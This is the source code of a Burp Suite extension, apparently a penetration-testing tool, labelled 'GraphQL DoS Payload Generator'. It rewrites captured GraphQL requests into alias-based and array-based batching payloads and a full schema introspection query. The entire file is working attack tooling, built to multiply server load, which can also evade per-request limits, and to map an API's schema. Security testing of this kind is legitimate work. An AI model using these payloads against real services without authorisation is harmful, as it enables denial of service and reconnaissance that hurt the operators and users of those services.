from burp import IBurpExtender, IContextMenuFactory
from javax.swing import JMenu, JMenuItem, JOptionPane
import json
import re

class BurpExtender(IBurpExtender, IContextMenuFactory):

    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        callbacks.setExtensionName("GraphQL DoS Payload Generator")
        callbacks.registerContextMenuFactory(self)
        print("=====================================================")
        print(" GraphQL - by Pawel Zdunek (AFINE)")
        print("=====================================================")

    def createMenuItems(self, invocation):
        self._invocation = invocation
        menu = JMenu("GraphQL Attacks")

        menu.add(JMenuItem("Generate Alias-based Batching", actionPerformed=lambda x: self.generate_alias_batching()))
        menu.add(JMenuItem("Generate Array-based Batching", actionPerformed=lambda x: self.generate_array_batching()))
        menu.add(JMenuItem("Run Introspection Query", actionPerformed=lambda x: self.generate_introspection_query()))

        return [menu]

    def get_selected_request(self):
        return self._invocation.getSelectedMessages()[0]

    def parse_request_json(self, request_response):
        request_info = self._helpers.analyzeRequest(request_response)
        body_bytes = request_response.getRequest()[request_info.getBodyOffset():]
        body = body_bytes.tostring()
        try:
            json_body = json.loads(body)
            return json_body, request_info.getHeaders()
        except Exception as e:
            print("[!] JSON parse error:", str(e))
            return None, None

    def rebuild_headers(self, headers, new_body_len):
        new_headers = list(headers)
        for i, h in enumerate(new_headers):
            if h.lower().startswith("content-length:"):
                new_headers[i] = "Content-Length: {}".format(new_body_len)
        return new_headers

    def extract_operation_type(self, query):
        match = re.match(r'\s*(query|mutation|subscription)', query)
        if match:
            return match.group(1)
        return "query"

    def extract_inner_block(self, query):
        start = query.find('{')
        end = query.rfind('}')
        if start == -1 or end == -1:
            return None
        return query[start + 1:end].strip()

    def inline_variables(self, query, variables):
        def replacer(match):
            var_name = match.group(1)
            if var_name not in variables:
                return match.group(0)
            val = variables[var_name]
            if isinstance(val, bool):
                return "true" if val else "false"
            elif isinstance(val, (int, float)):
                return str(val)
            else:
                return json.dumps(val)

        return re.sub(r'\$([a-zA-Z_][a-zA-Z0-9_]*)', replacer, query)

    def generate_alias_batching(self):
        request_response = self.get_selected_request()
        json_body, headers = self.parse_request_json(request_response)

        if not json_body or "query" not in json_body:
            print("[!] Invalid GraphQL body for alias batching")
            return

        num = JOptionPane.showInputDialog("Enter number of aliases (default: 10):")
        try:
            alias_count = int(num)
        except:
            alias_count = 10

        query = json_body["query"]
        variables = json_body.get("variables", {})
        operation_type = self.extract_operation_type(query)
        inlined_query = self.inline_variables(query, variables)
        inner_block = self.extract_inner_block(inlined_query)

        if not inner_block:
            print("[!] Could not extract inner GraphQL block")
            return

        batched_query = "{} {{\n".format(operation_type)
        for i in range(alias_count):
            batched_query += "  alias{}: {}\n".format(i, inner_block)
        batched_query += "}"

        new_payload = {
            "operationName": None,
            "variables": {},
            "query": batched_query
        }

        new_body = json.dumps(new_payload)
        new_headers = self.rebuild_headers(headers, len(new_body))
        new_request = self._helpers.buildHttpMessage(new_headers, new_body.encode("utf-8"))
        request_response.setRequest(new_request)

        print("[*] Alias-based batching applied with {} aliases.".format(alias_count))

    def generate_array_batching(self):
        request_response = self.get_selected_request()
        json_body, headers = self.parse_request_json(request_response)

        if not json_body or "query" not in json_body:
            print("[!] Invalid GraphQL body for array batching")
            return

        num = JOptionPane.showInputDialog("Enter number of array items (default: 10):")
        try:
            item_count = int(num)
        except:
            item_count = 10

        query = json_body.get("query", "")
        variables = json_body.get("variables", {})
        operation_name = json_body.get("operationName", None)

        batch = []
        for i in range(item_count):
            batch.append({
                "operationName": operation_name,
                "variables": variables,
                "query": query
            })

        new_body = json.dumps(batch)
        new_headers = self.rebuild_headers(headers, len(new_body))
        new_request = self._helpers.buildHttpMessage(new_headers, new_body.encode("utf-8"))
        request_response.setRequest(new_request)

        print("[*] Array-based batching applied with {} entries.".format(item_count))

    def generate_introspection_query(self):
        request_response = self.get_selected_request()
        _, headers = self.parse_request_json(request_response)

        introspection_query = {
            "query": "{__schema{queryType{name}mutationType{name}subscriptionType{name}types{...FullType}directives{name description locations args{...InputValue}}}}fragment FullType on __Type{kind name description fields(includeDeprecated:true){name description args{...InputValue}type{...TypeRef}isDeprecated deprecationReason}inputFields{...InputValue}interfaces{...TypeRef}enumValues(includeDeprecated:true){name description isDeprecated deprecationReason}possibleTypes{...TypeRef}}fragment InputValue on __InputValue{name description type{...TypeRef}defaultValue}fragment TypeRef on __Type{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name}}}}}}}}",
            "variables": {},
            "operationName": None
        }

        new_body = json.dumps(introspection_query)
        new_headers = self.rebuild_headers(headers, len(new_body))
        new_request = self._helpers.buildHttpMessage(new_headers, new_body.encode("utf-8"))
        request_response.setRequest(new_request)

        print("[*] Introspection query applied.")
